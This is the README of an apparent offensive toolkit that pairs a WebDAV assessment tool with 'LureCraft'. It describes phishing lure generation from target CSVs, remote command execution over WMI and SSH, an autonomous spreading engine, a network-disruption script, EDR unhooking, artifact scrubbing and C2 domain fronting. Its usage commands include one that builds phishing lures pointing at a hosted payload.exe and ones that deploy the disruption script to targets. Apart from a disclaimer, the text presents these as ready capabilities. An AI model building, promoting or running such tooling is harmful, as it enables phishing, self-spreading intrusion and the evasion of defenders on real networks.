# Enhanced WebDAV Security Assessment Tool (EWT) & LureCraft

The Enhanced WebDAV Security Assessment Tool (EWT) is a Python-based utility designed to help security professionals assess the security posture of WebDAV servers. It focuses on testing for vulnerabilities related to malicious file uploads and path manipulations, with a special emphasis on payloads embedded within SVG and CSS files.

**LureCraft** is an integrated sub-project focused on OSINT-driven initial access and post-exploitation, providing capabilities for generating phishing lures, executing lateral movement, and performing privilege escalation checks.

**SECURITY NOTICE:** This tool is intended for authorized security assessment and educational purposes ONLY. Misuse of this tool on systems for which you do not have explicit, written permission is illegal and unethical. The developers assume no liability and are not responsible for any misuse or damage caused by this program.

## Features

### EWT Core Features
*   **Flexible WebDAV Client**: Interacts with WebDAV servers using PUT, GET, DELETE, and PROPFIND. Supports basic authentication and SSL/TLS.
*   **SVG & CSS Payload Generation**: Generates a wide variety of SVG and CSS payloads to test for XSS, data exfiltration, and other vulnerabilities.
*   **Test Orchestration**: Run single, targeted tests or execute batches of tests from a JSON configuration file.
*   **Comprehensive Reporting**: Generates detailed Markdown reports summarizing test activities and security recommendations.
*   **Integrated WebDAV Server**: A lightweight, scriptable WebDAV server for local testing and payload hosting.

### LureCraft: Initial Access & Post-Exploitation
*   **OSINT-Driven Lure Generation**: `lure_generator.py` creates personalized phishing lures from CSV input. It generates `.url` files and accompanying email templates to entice targets.
*   **Remote Command Execution**:
    *   **Windows (WMI)**: `wmi_exec.py` provides a stealthy method for remote command execution on Windows hosts using WMI.
    *   **Linux (SSH)**: `ssh_exec.py` enables remote command execution and file transfer to Linux hosts over SSH.
*   **Stealthy Lateral Movement**:
    *   **Autonomous Spreading Engine**: `spreading_engine.py` enables autonomous lateral movement by scanning for and compromising new targets.
    *   **Network Disruption**: Includes the `netreset_dynamic.sh` script to reconfigure network settings on Debian/Ubuntu targets, potentially for persistence or to disrupt monitoring.
*   **Windows Privilege Escalation (Vertical Movement)**:
    *   **Snare Module**: `LureCraft/snare/snare.py` performs a variety of local privilege escalation checks on Windows systems.

### Advanced Features
*   **C2 Obfuscation & Hardening**: The WebDAV server can spoof its `Server` header and use TLS/SSL to protect C2 communications.
*   **Polymorphic C2 Infrastructure**: Includes modules for C2 domain fronting and a polymorphic engine to obfuscate C/C++ source code.
*   **EDR Evasion**: Features an in-memory EDR unhooking stager (`unhooker.cpp`) and a volatile artifact scrubber (`scrubber.cpp`).

## Requirements

*   Python 3.8+
*   External libraries: `requests`, `wsgidav`, `cheroot`, `textual`, `impacket`, `paramiko`

## Installation

1.  Clone the repository.
2.  Install the required libraries:
    ```bash
    pip install -r requirements.txt
    ```

## Usage

### Remote Command Execution (`ewt_cli.py remote`)

Execute commands on remote targets.

**Execute a command on Windows:**
```bash
python ewt_cli.py remote exec --os windows --target <TARGET_IP> --user <USER> --password <PASSWORD> "whoami"
```

**Execute a command on Linux:**
```bash
python ewt_cli.py remote exec --os linux --target <TARGET_IP> --user <USER> --key-file /path/to/id_rsa "uname -a"
```

**Deploy the network reset script on a Linux target (dry run):**
```bash
python ewt_cli.py remote deploy-netreset --target <TARGET_IP> --user <USER> --password <PASSWORD>
```

**Apply the network reset script on a Linux target:**
```bash
python ewt_cli.py remote deploy-netreset --target <TARGET_IP> --user <USER> --password <PASSWORD> --apply
```

### Lure Generation (`LureCraft/lure_generator.py`)

Generate phishing lures from a CSV file of targets.

```bash
python LureCraft/lure_generator.py --input-file targets.csv --payload-url "http://<YOUR_WEBDAV_SERVER>/payload.exe" --template performance_review --output-dir ./lures
```

### Privilege Escalation (`LureCraft/snare/snare.py`)

Run privilege escalation checks on a Windows host.

```bash
python LureCraft/snare/snare.py
```

## Textual User Interface (TUI)

The tool includes an interactive TUI. To run it:

```bash
python ewt_tui.py
```

## Disclaimer

This tool is for educational and authorized testing purposes only. The user is responsible for any and all actions performed using this tool.
